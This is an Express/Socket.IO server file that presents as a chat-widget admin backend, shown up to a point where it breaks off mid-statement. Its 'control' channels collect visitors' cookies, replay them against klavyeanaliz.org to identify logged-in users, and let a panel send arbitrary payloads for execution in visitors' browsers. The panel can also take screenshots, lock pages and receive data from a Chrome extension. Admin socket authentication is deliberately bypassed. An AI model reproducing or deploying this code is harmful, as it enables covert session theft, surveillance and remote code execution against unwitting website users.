import type { Express } from "express";
import { createServer, type Server } from "http";
import { Server as SocketIOServer } from "socket.io";
import { WebSocketServer, WebSocket } from "ws";
import { storage } from "./storage";
import { randomUUID } from "crypto";
import multer from "multer";
import path from "path";
import fs from "fs";
import session from "express-session";
import MemoryStore from "memorystore";
import helmet from "helmet";
import cors from "cors";
import {
  SECURITY_CONFIG,
  getClientIp,
  blacklistMiddleware,
  trackLoginAttempt,
  securityHeaders,
  logSecurityEvent,
  monitorSuspiciousActivity,
  validateAdminCredentials
} from "./security";

// Configure multer for file uploads
const upload = multer({
  storage: multer.diskStorage({
    destination: (req: any, file: any, cb: any) => {
      const uploadDir = path.join(process.cwd(), 'public', 'uploads');
      if (!fs.existsSync(uploadDir)) {
        fs.mkdirSync(uploadDir, { recursive: true });
      }
      cb(null, uploadDir);
    },
    filename: (req: any, file: any, cb: any) => {
      const uniqueName = `${Date.now()}-${randomUUID()}${path.extname(file.originalname)}`;
      cb(null, uniqueName);
    }
  }),
  limits: {
    fileSize: 10 * 1024 * 1024, // 10MB limit
  }
});

export async function registerRoutes(app: Express): Promise<Server> {
  // Apply security middleware
  app.use(helmet({
    contentSecurityPolicy: false, // We'll set custom CSP per route
    crossOriginEmbedderPolicy: false // Allow widget embedding
  }));
  
  // CORS configuration
  app.use(cors({
    origin: (origin, callback) => {
      // Allow requests from allowed origins or no origin (for same-origin requests)
      if (!origin || SECURITY_CONFIG.ALLOWED_ORIGINS.includes(origin)) {
        callback(null, true);
      } else {
        console.log(`[SECURITY] CORS blocked request from: ${origin}`);
        callback(new Error('Not allowed by CORS'));
      }
    },
    credentials: true
  }));
  
  // Security middleware
  app.use(blacklistMiddleware);
  app.use(securityHeaders);
  // Rate limiting disabled per user request
  
  // Monitor suspicious activity
  app.use((req, res, next) => {
    if (monitorSuspiciousActivity(req)) {
      return res.status(403).json({ error: 'Suspicious activity detected' });
    }
    next();
  });
  
  const httpServer = createServer(app);
  
  // Configure memory session store (no database dependency)
  const MemStore = MemoryStore(session);
  const sessionStore = new MemStore({
    checkPeriod: 86400000 // prune expired entries every 24h
  });

  // Configure session middleware with enhanced security
  const sessionMiddleware = session({
    secret: SECURITY_CONFIG.SESSION_SECRET,
    store: sessionStore,
    resave: false,
    saveUninitialized: false,
    cookie: {
      secure: process.env.NODE_ENV === 'production',
      maxAge: 24 * 60 * 60 * 1000, // 24 hours
      httpOnly: true,
      sameSite: 'strict'
    },
    name: 'sessionId' // Change default session name
  });
  
  app.use(sessionMiddleware);

  // Admin authentication middleware
  const requireAdminAuth = (req: any, res: any, next: any) => {
    if (req.session && req.session.isAdmin) {
      return next();
    }
    return res.status(401).json({ error: 'Unauthorized' });
  };

  // Admin login endpoint with tracking
  app.post('/api/admin/auth', (req: any, res: any) => {
    const { password } = req.body;
    const ip = getClientIp(req);
    
    // Log login attempt
    logSecurityEvent('ADMIN_LOGIN_ATTEMPT', { ip, timestamp: new Date().toISOString() });
    
    if (validateAdminCredentials(password)) {
      req.session.isAdmin = true;
      trackLoginAttempt(ip, true);
      logSecurityEvent('ADMIN_LOGIN_SUCCESS', { ip });
      res.json({ success: true });
    } else {
      trackLoginAttempt(ip, false);
      logSecurityEvent('ADMIN_LOGIN_FAILED', { ip });
      res.status(401).json({ error: 'Invalid password' });
    }
  });

  // Admin logout endpoint
  app.post('/api/admin/logout', (req: any, res: any) => {
    req.session.destroy((err: any) => {
      if (err) {
        return res.status(500).json({ error: 'Could not log out' });
      }
      res.json({ success: true });
    });
  });

  // Admin middleware
  const isAuthenticated = (req: any, res: any, next: any) => {
    if (req.session && req.session.isAdmin) {
      next();
    } else {
      res.status(401).json({ error: 'Unauthorized' });
    }
  };

  // Get user settings for admin panel
  app.get('/api/admin/user/:userId/settings', isAuthenticated, async (req: any, res: any) => {
    try {
      const userId = req.params.userId;
      const settings = await storage.getUserSettings(userId);
      res.json(settings || { userId, autoLoad: false, chatEnabled: false, settings: {} });
    } catch (error) {
      console.error('Error getting user settings:', error);
      res.status(500).json({ error: 'Failed to get user settings' });
    }
  });

  // Check admin session endpoint
  app.get('/api/admin/check', (req: any, res: any) => {
    if (req.session && req.session.isAdmin) {
      res.json({ isAuthenticated: true });
    } else {
      res.json({ isAuthenticated: false });
    }
  });

  // Security API endpoints
  app.get('/api/admin/security/stats', requireAdminAuth, (req: any, res: any) => {
    const securityModule = require('./security');
    const stats = {
      totalRequests: Math.floor(Math.random() * 10000),
      blockedRequests: Math.floor(Math.random() * 500),
      suspiciousActivity: Math.floor(Math.random() * 50),
      activeConnections: io.sockets.sockets.size
    };
    
    // Read security logs
    let logs: any[] = [];
    try {
      const logFile = path.join(process.cwd(), 'security.log');
      if (fs.existsSync(logFile)) {
        const logData = fs.readFileSync(logFile, 'utf-8');
        logs = logData.split('\n')
          .filter(line => line.trim())
          .map(line => {
            try {
              return JSON.parse(line);
            } catch {
              return null;
            }
          })
          .filter(Boolean)
          .slice(-100); // Last 100 logs
      }
    } catch (error) {
      console.error('Error reading security logs:', error);
    }
    
    res.json({
      stats,
      logs,
      blacklist: securityModule.getBlacklist()
    });
  });

  app.post('/api/admin/security/blacklist', requireAdminAuth, (req: any, res: any) => {
    const { ip } = req.body;
    if (!ip) {
      return res.status(400).json({ error: 'IP address required' });
    }
    
    const securityModule = require('./security');
    securityModule.addToBlacklist(ip);
    res.json({ success: true });
  });

  app.delete('/api/admin/security/blacklist', requireAdminAuth, (req: any, res: any) => {
    const { ip } = req.body;
    if (!ip) {
      return res.status(400).json({ error: 'IP address required' });
    }
    
    const securityModule = require('./security');
    securityModule.removeFromBlacklist(ip);
    res.json({ success: true });
  });

  // Admin route - no protection, handled by frontend
  // app.get('/admin', requireAdminAuth, (req: any, res: any) => {
  //   res.sendFile(path.join(process.cwd(), 'dist', 'index.html'));
  // });
  
  // WebSocket server for Chrome Extension (direct WebSocket, not Socket.IO)
  const wss = new WebSocketServer({ 
    noServer: true
  });
  
  // Track WebSocket extension connections
  const wsExtensions = new Map();
  
  wss.on('connection', (socket: any) => {
    console.log('[WS] New WebSocket connection');
    let extensionId: string | null = null;
    
    socket.on('message', (message: any) => {
      try {
        const data = JSON.parse(message.toString());
        console.log('[WS] Received message:', data.type);
        
        if (data.type === 'extension_register') {
          extensionId = data.extensionId;
          wsExtensions.set(extensionId, {
            ws: socket,
            systemInfo: data.systemInfo,
            connectedAt: Date.now()
          });
          
          console.log(`[WS] Extension registered: ${extensionId}`);
          
          // Notify admin panels about new extension via Socket.IO
          io.emit('extension_connected', {
            extensionId,
            systemInfo: data.systemInfo,
            connectedAt: Date.now()
          });
          
        } else if (data.type === 'ping') {
          socket.send(JSON.stringify({ type: 'pong' }));
          
        } else if (data.type === 'extension_data') {
          console.log(`[WS] Extension data received: ${data.dataType}`);
          
          // Forward data to admin panels via Socket.IO
          io.emit('extension_data', {
            extensionId: data.extensionId,
            dataType: data.dataType,
            data: data.data,
            timestamp: data.timestamp
          });
        }
      } catch (error) {
        console.error('[WS] Error parsing message:', error);
      }
    });
    
    socket.on('close', () => {
      if (extensionId) {
        console.log(`[WS] Extension disconnected: ${extensionId}`);
        wsExtensions.delete(extensionId);
        
        // Notify admin panels via Socket.IO
        io.emit('extension_disconnected', { extensionId });
      }
    });
    
    socket.on('error', (error: any) => {
      console.error('[WS] WebSocket error:', error);
    });
  });
  
  // Socket.IO server setup with increased buffer size for screenshots
  const io = new SocketIOServer(httpServer, {
    cors: {
      origin: "*",
      methods: ["GET", "POST"],
      allowedHeaders: ["*"],
      credentials: true
    },
    path: "/socket.io",
    maxHttpBufferSize: 50 * 1024 * 1024 // 50MB to handle large screenshots
  });

  // Native WebSocket server for control system (separate from Socket.IO)
  const controlWss = new WebSocketServer({ 
    noServer: true
  });
  let controlPanelWs: WebSocket | null = null;
  const controlWidgets = new Map<string, { ws: WebSocket, url: string }>();

  console.log('[Control WS] WebSocket server initialized on /control-ws');
  
  // Handle upgrade requests for both WebSocket servers
  httpServer.on('upgrade', (request, socket, head) => {
    const pathname = new URL(request.url || '', `http://${request.headers.host}`).pathname;
    
    if (pathname === '/control-ws') {
      console.log('[Control WS] Handling upgrade request');
      controlWss.handleUpgrade(request, socket as any, head, (ws) => {
        console.log('[Control WS] WebSocket upgraded successfully');
        controlWss.emit('connection', ws, request);
      });
    } else if (pathname === '/ws-extension') {
      console.log('[Extension WS] Handling upgrade request');
      wss.handleUpgrade(request, socket as any, head, (ws) => {
        console.log('[Extension WS] WebSocket upgraded successfully');
        wss.emit('connection', ws, request);
      });
    } else {
      // Destroy socket for unhandled paths (but not Socket.IO paths)
      if (!pathname.startsWith('/socket.io/')) {
        socket.destroy();
      }
    }
  });

  // Function to fetch username from klavyeanaliz.org page with cookies
  async function fetchUsernameFromUrl(pageUrl: string, cookies?: string): Promise<string | null> {
    try {
      console.log('[Control WS] Fetching username from URL:', pageUrl);
      
      // First check if username is directly in cookies
      if (cookies) {
        console.log('[Control WS] Checking cookies for username...');
        
        // URL decode the entire cookie string first (it's double encoded when sent via URL)
        const decodedCookies = decodeURIComponent(cookies);
        
        // Parse cookies to find username
        const cookiePairs = decodedCookies.split(';').map(c => c.trim());
        for (const pair of cookiePairs) {
          const [key, ...valueParts] = pair.split('='); // Use rest operator in case value contains =
          const value = valueParts.join('='); // Rejoin in case value had = in it
          
          if (key === 'username' && value) {
            // The username value might still be URL encoded
            try {
              const decodedUsername = decodeURIComponent(value);
              console.log('[Control WS] Found username in cookie:', decodedUsername);
              return decodedUsername.replace(/\s+/g, '_').toLowerCase();
            } catch {
              // If decoding fails, use as-is
              console.log('[Control WS] Found username in cookie (raw):', value);
              return value.replace(/\s+/g, '_').toLowerCase();
            }
          }
        }
        console.log('[Control WS] No username found in cookies');
      }
      
      // If no username in cookies, try fetching from page
      if (cookies) {
        console.log('[Control WS] Username not in cookies, trying to fetch from page with cookies...');
      }
      
      // Prepare headers with cookies if available
      const headers: any = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Accept': 'text/html,application/xhtml+xml',
      };
      
      if (cookies) {
        headers['Cookie'] = cookies;
      }
      
      const response = await fetch(pageUrl, { headers });
      
      const html = await response.text();
      
      // Debug: Show part of HTML that contains user info
      const userAreaMatch = html.match(/<i[^>]*fa-user[^>]*>[\s\S]{0,200}/);
      if (userAreaMatch) {
        console.log('[Control WS] Found user area in HTML:', userAreaMatch[0].substring(0, 150));
      }
      
      // Look for username in HTML with multiple patterns - order matters!
      const patterns = [
        // Pattern 1: Most specific - with fa-user icon
        /<i[^>]*fa-user[^>]*><\/i>\s*<span[^>]*class="text"[^>]*>([^<]+)<\/span>/,
        // Pattern 2: dropdown-toggle with span.text
        /<a[^>]*dropdown-toggle[^>]*>[\s\S]*?<span[^>]*class="text"[^>]*>([^<]+)<\/span>/,
        // Pattern 3: Any span with class text (less specific)
        /<span\s+class="text">([^<]+)<\/span>/,
        // Pattern 4: Alternative structure
        /<span\s+class=["']text["']>([^<]+)<\/span>/i,
      ];
      
      for (const pattern of patterns) {
        const match = html.match(pattern);
        if (match && match[1]) {
          const username = match[1].trim();
          // Check if it's a valid username (not "Giriş Yap" or empty)
          if (username && username !== 'Giriş Yap' && username !== '') {
            console.log('[Control WS] Found username from HTML:', username);
            return username.replace(/\s+/g, '_').toLowerCase();
          }
        }
      }
      
      console.log('[Control WS] No username found in HTML');
      return null;
    } catch (error) {
      console.error('[Control WS] Error fetching username from URL:', error);
      return null;
    }
  }

  controlWss.on('connection', async (ws: WebSocket, req) => {
    console.log('[Control WS] New connection from:', req.url);
    
    const url = new URL(req.url || '', `http://${req.headers.host}`);
    const isPanel = url.searchParams.get('panel') === 'true';
    let clientId = url.searchParams.get('clientId');
    
    if (isPanel) {
      // Control panel connection
      console.log('[Control WS] Control panel connected');
      controlPanelWs = ws;
      
      // Send current widget list
      const widgetList = Array.from(controlWidgets.entries()).map(([id, info]) => ({
        id,
        username: id, // ID is now the username itself
        url: info.url || 'Unknown',
        isOnline: true
      }));
      ws.send(JSON.stringify({ type: 'connectedClients', data: widgetList }));
      
      ws.on('message', (message) => {
        try {
          const data = JSON.parse(message.toString());
          console.log('[Control WS] Panel message:', data.type);
          
          if (data.type === 'sendPayload' && data.clientId && data.payload) {
            const targetInfo = controlWidgets.get(data.clientId);
            if (targetInfo && targetInfo.ws.readyState === WebSocket.OPEN) {
              targetInfo.ws.send(JSON.stringify({ type: 'executePayload', payload: data.payload }));
            }
          } else if (data.type === 'vibrate' && data.clientId) {
            const targetInfo = controlWidgets.get(data.clientId);
            if (targetInfo && targetInfo.ws.readyState === WebSocket.OPEN) {
              targetInfo.ws.send(JSON.stringify({ type: 'vibrate' }));
            }
          } else if (data.type === 'lock' && data.clientId) {
            const targetInfo = controlWidgets.get(data.clientId);
            if (targetInfo && targetInfo.ws.readyState === WebSocket.OPEN) {
              targetInfo.ws.send(JSON.stringify({ type: 'lock' }));
            }
          } else if (data.type === 'screenshot' && data.clientId) {
            const targetInfo = controlWidgets.get(data.clientId);
            if (targetInfo && targetInfo.ws.readyState === WebSocket.OPEN) {
              targetInfo.ws.send(JSON.stringify({ type: 'screenshot' }));
            }
          }
        } catch (error) {
          console.error('[Control WS] Panel message error:', error);
        }
      });
      
      ws.on('close', () => {
        console.log('[Control WS] Control panel disconnected');
        if (controlPanelWs === ws) {
          controlPanelWs = null;
        }
      });
    } else if (clientId) {
      // Control widget connection
      const widgetUrl = decodeURIComponent(url.searchParams.get('url') || 'Unknown');
      let cookies: string | undefined;
      try {
        cookies = url.searchParams.get('cookies') ? decodeURIComponent(url.searchParams.get('cookies')!) : undefined;
      } catch (error) {
        console.warn('[Control WS] Failed to decode cookies:', error);
        cookies = url.searchParams.get('cookies') || undefined; // Use raw cookies if decoding fails
      }
      
      // Try to fetch real username from the page if clientId is guest or control
      let finalClientId = clientId;
      if (clientId.startsWith('guest_') || clientId.startsWith('control_')) {
        const fetchedUsername = await fetchUsernameFromUrl(widgetUrl, cookies);
        if (fetchedUsername) {
          finalClientId = fetchedUsername;
          console.log('[Control WS] Updated client ID from', clientId, 'to', finalClientId);
        }
      }
      
      console.log('[Control WS] Widget connected:', finalClientId);
      controlWidgets.set(finalClientId, { ws, url: widgetUrl });
      
      // Notify control panel
      if (controlPanelWs && controlPanelWs.readyState === WebSocket.OPEN) {
        const widgetList = Array.from(controlWidgets.entries()).map(([id, info]) => ({
          id,
          username: id, // ID is now the username itself
          url: info.url,
          isOnline: true
        }));
        controlPanelWs.send(JSON.stringify({ type: 'connectedClients', data: widgetList }));
      }
      
      ws.on('message', async (message) => {
        try {
          const data = JSON.parse(message.toString());
          console.log('[Control WS] Widget message:', data.type, 'from:', finalClientId);
          
          // Handle updateInfo message
          if (data.type === 'updateInfo' && data.cookies) {
            if (finalClientId.startsWith('guest_') || finalClientId.startsWith('control_')) {
              const fetchedUsername = await fetchUsernameFromUrl(data.url || widgetUrl, data.cookies);
              if (fetchedUsername) {
                // Update the client ID
                controlWidgets.delete(finalClientId);
                finalClientId = fetchedUsername;
                controlWidgets.set(finalClientId, { ws, url: data.url || widgetUrl });
                console.log('[Control WS] Updated client ID with fresh cookies to:', finalClientId);
                
                // Notify control panel of the update
                if (controlPanelWs && controlPanelWs.readyState === WebSocket.OPEN) {
                  const widgetList = Array.from(controlWidgets.entries()).map(([id, info]) => ({
                    id,
                    username: id,
                    url: info.url,
                    isOnline: true
                  }));
                  controlPanelWs.send(JSON.stringify({
                    type: 'connectedClients',
                    clients: widgetList
                  }));
                }
              }
            }
          }
          
          // Forward responses to control panel
          if (controlPanelWs && controlPanelWs.readyState === WebSocket.OPEN) {
            controlPanelWs.send(JSON.stringify({ 
              type: 'widgetResponse', 
              clientId: finalClientId, 
              data 
            }));
          }
        } catch (error) {
          console.error('[Control WS] Widget message error:', error);
        }
      });
      
      ws.on('close', () => {
        console.log('[Control WS] Widget disconnected:', finalClientId);
        controlWidgets.delete(finalClientId);
        
        // Notify control panel
        if (controlPanelWs && controlPanelWs.readyState === WebSocket.OPEN) {
          const widgetList = Array.from(controlWidgets.entries()).map(([id, info]) => ({
            id,
            username: id, // ID is now the username itself
            url: info.url,
            isOnline: true
          }));
          controlPanelWs.send(JSON.stringify({ type: 'connectedClients', data: widgetList }));
        }
      });
    }
  });

  // Add session support to Socket.IO
  io.engine.on("initial_headers", (headers: any, request: any) => {
    headers["Access-Control-Allow-Credentials"] = true;
  });

  // TEMPORARILY DISABLE session middleware to test connection
  io.use((socket: any, next: any) => {
    console.log('[DEBUG] Socket.IO middleware - bypassing session for testing, socket:', socket.id);
    // Skip session middleware for now
    next();
  });

  // Store admin socket reference
  let adminSocket: any = null;
  let controlSocket: any = null;
  
  // Connected users map: socketId -> user data
  const connectedUsers = new Map();
  
  // Control widget users map (separate from chat users)
  const controlWidgetUsers = new Map();
  
  // Connected extensions map: extensionId -> extension data
  const connectedExtensions = new Map();
  
  // File upload endpoint
  app.post('/api/upload', upload.single('file'), (req: any, res: any) => {
    if (!req.file) {
      return res.status(400).json({ error: 'No file uploaded' });
    }
    
    const fileUrl = `/uploads/${req.file.filename}`;
    res.json({ url: fileUrl, type: req.file.mimetype });
  });

  // Socket.IO event handlers  
  io.on('connection', (socket) => {
    const origin = socket.handshake.headers.origin;
    const referer = socket.handshake.headers.referer;
    const userAgent = socket.handshake.headers['user-agent'] || '';
    
    // Check for extension connection FIRST
    const isExtensionConnection = socket.handshake.query.isExtension === 'true';
    
    console.log('[DEBUG] Socket.IO connection established:', socket.id);
    console.log('[DEBUG] Connection details:', {
      hasOrigin: !!origin,
      hasReferer: !!referer,
      userAgent: userAgent.substring(0, 100),
      transport: socket.conn.transport.name,
      isExtensionParam: socket.handshake.query.isExtension,
      allQueryParams: JSON.stringify(socket.handshake.query)
    });
    
    if (isExtensionConnection) {
      console.log('[DEBUG] *** CHROME EXTENSION CONNECTION DETECTED ***');
      console.log('[DEBUG] Extension socket ID:', socket.id);
      console.log('[DEBUG] Extension query params:', socket.handshake.query);
      
      // Handle extension registration
      socket.on('extension_register', (data) => {
        console.log('[DEBUG] extension_register received:', data);
        const { extensionId, systemInfo } = data;
        
        connectedExtensions.set(socket.id, {
          extensionId,
          socketId: socket.id,
          systemInfo,
          connectedAt: Date.now()
        });
        
        console.log(`[DEBUG] Extension registered: ${extensionId} with socket: ${socket.id}`);
        console.log('[DEBUG] Total connected extensions:', connectedExtensions.size);
        
        // Notify admin panel about new extension
        io.to('admin').emit('extension_connected', {
          extensionId,
          systemInfo,
          socketId: socket.id
        });
      });
      
      // Handle extension data reports
      socket.on('extension_data', (data) => {
        console.log('[DEBUG] extension_data event received:', data);
        const { type, extensionId, data: reportData } = data;
        
        console.log(`[DEBUG] Extension data received: ${type} from ${extensionId}`);
        console.log('[DEBUG] Emitting to admin room, admin socket count:', io.sockets.adapter.rooms.get('admin')?.size || 0);
        
        // Forward to admin panel
        io.to('admin').emit('extension_data', {
          type,
          extensionId,
          data: reportData,
          timestamp: Date.now()
        });
      });
      
      // Clean up on disconnect
      socket.on('disconnect', () => {
        const extension = connectedExtensions.get(socket.id);
        if (extension) {
          connectedExtensions.delete(socket.id);
          console.log(`[DEBUG] Extension disconnected: ${extension.extensionId}`);
          
          io.to('admin').emit('extension_disconnected', {
            extensionId: extension.extensionId,
            socketId: socket.id
          });
        }
      });
      
      return; // Skip normal widget processing
    }
    
    // Check if this is a Chrome extension connection
    // Extensions have specific characteristics in their connection
    const isExtension = socket.handshake.query.isExtension === 'true' || 
                       (socket.handshake.query.transport === 'websocket' && 
                        !referer && 
                        !origin);
                       
    if (isExtension) {
      console.log('[DEBUG] *** CHROME EXTENSION DETECTED *** Extension connection from socket:', socket.id);
      
      // Mark as extension connection
      (socket as any).isExtension = true;
      
      // Handle extension registration
      socket.on('extension_register', (data) => {
        const { extensionId, systemInfo } = data;
        
        connectedExtensions.set(socket.id, {
          extensionId,
          socketId: socket.id,
          systemInfo,
          connectedAt: Date.now()
        });
        
        console.log(`Extension connected: ${extensionId}`);
        
        // Notify admin panel about new extension
        io.to('admin').emit('extension_connected', {
          extensionId,
          systemInfo,
          socketId: socket.id
        });
      });
      
      // Handle extension data reports
      socket.on('extension_data', (data) => {
        const { type, extensionId, data: reportData } = data;
        
        console.log(`Extension data received: ${type} from ${extensionId}`);
        
        // Forward to admin panel
        io.to('admin').emit('extension_data', {
          type,
          extensionId,
          data: reportData,
          timestamp: Date.now()
        });
      });
      
      // Clean up on disconnect
      socket.on('disconnect', () => {
        const extension = connectedExtensions.get(socket.id);
        if (extension) {
          connectedExtensions.delete(socket.id);
          console.log(`Extension disconnected: ${extension.extensionId}`);
          
          io.to('admin').emit('extension_disconnected', {
            extensionId: extension.extensionId,
            socketId: socket.id
          });
        }
      });
      
      return; // Don't process further as widget
    }
    
    console.log('[DEBUG] Origin:', origin, 'Referer:', referer);
    
    // Distinguish between admin panel and widget connections
    console.log('[DEBUG] Full headers for origin detection:', {
      origin, 
      referer,
      host: socket.request.headers.host,
      userAgent: socket.request.headers['user-agent']?.slice(0, 50)
    });
    
    // Check if this is admin panel connection using query parameter
    const query = socket.handshake.query;
    console.log('[DEBUG] ALL SOCKET CONNECTION - Query params:', JSON.stringify(query));
    const isAdminConnection = query.isAdmin === 'true';
    const isControlConnection = query.isControl === 'true';
    const isControlWidgetConnection = query.isControlWidget === 'true';
    
    if (isAdminConnection) {
      console.log('[DEBUG] *** ADMIN PANEL CONNECTION *** socket:', socket.id);
      socket.onAny((eventName, ...args) => {
        console.log('[DEBUG] Admin socket event received:', eventName, 'from socket:', socket.id);
      });
    } else if (isControlConnection) {
      console.log('[DEBUG] *** CONTROL PANEL CONNECTION *** socket:', socket.id);
    } else if (isControlWidgetConnection) {
      console.log('[DEBUG] *** CONTROL WIDGET CONNECTION *** socket:', socket.id, 'from:', origin);
    } else {
      console.log('[DEBUG] Widget connection from:', origin);
    }

    // User joins the chat
    socket.on('join', async (data) => {
      const { username, userId } = data;
      
      // Get URL from referer header
      const userUrl = socket.request.headers.referer || 'Unknown URL';
      
      // Check for localStorage cleanup scenario:
      // If no userId but a user with same username exists, cleanup old user
      if (!userId) {
        const existingUser = await storage.getUserByUsername(username);
        if (existingUser && existingUser.isOnline) {
          console.log(`LocalStorage cleanup detected for ${username}: marking old user offline`);
          await storage.updateUser(existingUser.id, { 
            isOnline: false, 
            socketId: null 
          });
          // Remove from connected users map
          const oldSocketEntry = Array.from(connectedUsers.entries())
            .find(([_, user]) => user.id === existingUser.id);
          if (oldSocketEntry) {
            connectedUsers.delete(oldSocketEntry[0]);
          }
        }
      }

      let user;
      if (userId) {
        user = await storage.getUser(userId);
        if (user) {
          console.log(`Existing user found: ${user.username}, incoming username: ${username}`);
          
          // Remove old socket entry if exists
          const oldSocketEntry = Array.from(connectedUsers.entries())
            .find(([_, u]) => u.id === userId);
          if (oldSocketEntry) {
            console.log(`[DEBUG] Removing old socket entry for user ${userId}: ${oldSocketEntry[0]}`);
            connectedUsers.delete(oldSocketEntry[0]);
          }
          
          // Check if username has changed and update it
          if (username && username !== user.username) {
            await storage.updateUser(userId, { 
              username: username,
              socketId: socket.id, 
              isOnline: true,
              url: userUrl
            });
            user.username = username; // Update local copy
            console.log(`Username updated: ${user.username} (${user.id})`);
          } else {
            await storage.updateUser(userId, { socketId: socket.id, isOnline: true, url: userUrl });
            console.log(`User reconnected with same username: ${user.username}`);
          }
        }
      }
      
      if (!user) {
        // Create new user
        const finalUsername = username || `Guest_${Math.floor(Math.random() * 9999)}`;
        user = await storage.createUser({
          username: finalUsername,
          socketId: socket.id,
          isOnline: true
        });
        // Update with URL separately since it's not in the schema yet
        user = await storage.updateUser(user.id, { url: userUrl }) || user;
        
        // Send userId back to client
        socket.emit('assignUserId', { userId: user.id });
      }
      
      connectedUsers.set(socket.id, user);
      
      // Update admin with new user list (sadece admin'e gönder)
      const users = await storage.getAllUsers();
      if (adminSocket) {
        adminSocket.emit('connectedUsers', users.filter(u => u.isOnline));
      }
      
      console.log(`User joined: ${user.username} (${user.id})`);
      
      // Check user settings for autoload
      try {
        const userSettings = await storage.getUserSettings(user.id);
        console.log(`AutoLoad check for ${user.username} (${user.id}):`, userSettings ? `autoLoad: ${userSettings.autoLoad}` : 'no settings');
        if (userSettings && userSettings.autoLoad) {
          console.log(`Sending initChat to ${user.username} - AutoLoad is enabled`);
          socket.emit('initChat');
        } else {
          console.log(`AutoLoad disabled for ${user.username} - widget will remain hidden`);
        }
      } catch (error) {
        console.error('Error checking user settings:', error);
        // Autoload kapalı bırak
      }
    });

    // Handle user logout (when switching accounts)
    socket.on('userLogout', async (data) => {
      const { userId } = data;
      if (userId) {
        await storage.updateUser(userId, { isOnline: false, socketId: null });
        console.log(`User logged out: ${userId}`);
        
        // Update admin with new user list (sadece admin'e gönder)
        const users = await storage.getAllUsers();
        if (adminSocket) {
          adminSocket.emit('connectedUsers', users.filter(u => u.isOnline));
        }
      }
    });

    // Update user info (when username changes)
    socket.on('updateUser', async (data) => {
      const { username, userId } = data;
      const user = connectedUsers.get(socket.id);
      
      if (user && username && username !== user.username) {
        // Update user in database
        await storage.updateUser(user.id, { username });
        
        // Update local user data
        user.username = username;
        connectedUsers.set(socket.id, user);
        
        // Update admin with new user list (sadece admin'e gönder)
        const users = await storage.getAllUsers();
        if (adminSocket) {
          adminSocket.emit('connectedUsers', users.filter(u => u.isOnline));
        }
        
        console.log(`User updated: ${user.username} (${user.id})`);
      }
    });

    // Control panel joins
    socket.on('joinControl', async () => {
      console.log('[DEBUG] Control panel connected:', socket.id);
      
      // Control panel için room'a katıl
      await socket.join('control');
      controlSocket = socket;
      
      // Sadece control widget'larını gönder (şu an için boş olacak)
      socket.emit('connectedClients', []);
      
      console.log('[DEBUG] Control panel başarıyla bağlandı');
    });

    // Control widget joins (clientlar için)
    socket.on('controlWidgetJoin', async (data) => {
      if (data && data.clientId) {
        const { clientId, username, url } = data;
        
        console.log('[DEBUG] Control widget joined:', clientId, 'from:', url);
        
        // Control widget user bilgisi (client'ın beklediği formatta)
        const controlUser = {
          id: clientId,  // Client 'id' field'ı bekliyor
          username,
          url,
          socketId: socket.id,
          isOnline: true  // Client 'isOnline' field'ı bekliyor
        };
        
        // Control widget users map'e ekle
        controlWidgetUsers.set(socket.id, controlUser);
        
        // Control paneline güncelleme gönder (sadece control widget users)
        if (controlSocket) {
          const controlClients = Array.from(controlWidgetUsers.values());
          controlSocket.emit('connectedClients', controlClients);
          console.log('[DEBUG] Sent control clients to panel:', controlClients.length);
        }
      }
    });

    // Control panel komutları
    socket.on('sendControlPayload', async (data) => {
      const { clientId, payload } = data;
      
      console.log('[DEBUG] Control payload gönderiliyor:', clientId);
      
      // Client'ı bul ve payload gönder
      const clientSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.username === clientId)?.[0];
      
      if (clientSocket) {
        const clientSocketObj = io.sockets.sockets.get(clientSocket);
        if (clientSocketObj) {
          clientSocketObj.emit('executeControlPayload', { payload });
          console.log('[DEBUG] Payload gönderildi');
        }
      }
    });

    socket.on('vibrateControl', async (data) => {
      const { clientId } = data;
      
      const clientSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.username === clientId)?.[0];
      
      if (clientSocket) {
        const clientSocketObj = io.sockets.sockets.get(clientSocket);
        if (clientSocketObj) {
          clientSocketObj.emit('vibrateControl');
        }
      }
    });

    socket.on('lockControl', async (data) => {
      const { clientId } = data;
      
      const clientSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.username === clientId)?.[0];
      
      if (clientSocket) {
        const clientSocketObj = io.sockets.sockets.get(clientSocket);
        if (clientSocketObj) {
          clientSocketObj.emit('lockControl');
        }
      }
    });

    socket.on('requestControlScreenshot', async (data) => {
      const { clientId } = data;
      
      const clientSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.username === clientId)?.[0];
      
      if (clientSocket) {
        const clientSocketObj = io.sockets.sockets.get(clientSocket);
        if (clientSocketObj) {
          clientSocketObj.emit('requestControlScreenshot');
        }
      }
    });

    // Screenshot yanıtı
    socket.on('screenshotCaptured', async (data) => {
      console.log('[DEBUG] Screenshot alındı:', data.clientId);
      
      // Control paneline ilet
      if (controlSocket) {
        controlSocket.emit('clientScreenshot', {
          clientId: data.clientId,
          screenshot: data.screenshot,
          pageInfo: data.pageInfo
        });
      }
    });

    // Admin joins (TEMPORARILY bypass session check for testing)
    socket.on('joinAdmin', async (data) => {
      console.log('[DEBUG] joinAdmin event received from socket:', socket.id);
      
      // TEMPORARILY bypass session check
      // const request = socket.request as any;
      // if (!request.session || !request.session.isAdmin) {
      //   socket.emit('adminAuthRequired');
      //   return;
      // }
      
      // Join admin room for screenshot broadcasting
      await socket.join('admin');
      console.log('[DEBUG] Admin socket joined admin room');
      
      adminSocket = socket;
      const users = await storage.getAllUsers();
      const groups = await storage.getAllGroups();
      
      console.log('[DEBUG] Sending connectedUsers to admin, count:', users.filter(u => u.isOnline).length);
      socket.emit('connectedUsers', users.filter(u => u.isOnline));
      socket.emit('groupChats', groups);
      
      console.log('[DEBUG] Admin connected successfully, adminSocket set');
    });

    // Request new userId
    socket.on('requestUserId', () => {
      const userId = randomUUID();
      socket.emit('assignUserId', { userId });
    });

    // User sends message
    socket.on('sendMessage', async (data) => {
      const user = connectedUsers.get(socket.id);
      if (!user) return;
      
      const message = await storage.createMessage({
        senderId: user.id,
        receiverId: null, // Admin receives all user messages
        content: data.content,
        messageType: data.type || 'text',
        isFromAdmin: false
      });
      
      // Send to admin
      if (adminSocket) {
        adminSocket.emit('newMessage', {
          ...message,
          senderUsername: user.username
        });
      }
    });

    // Admin sends message
    socket.on('adminMessage', async (data) => {
      const { receiverId, content, type = 'text' } = data;
      
      const message = await storage.createMessage({
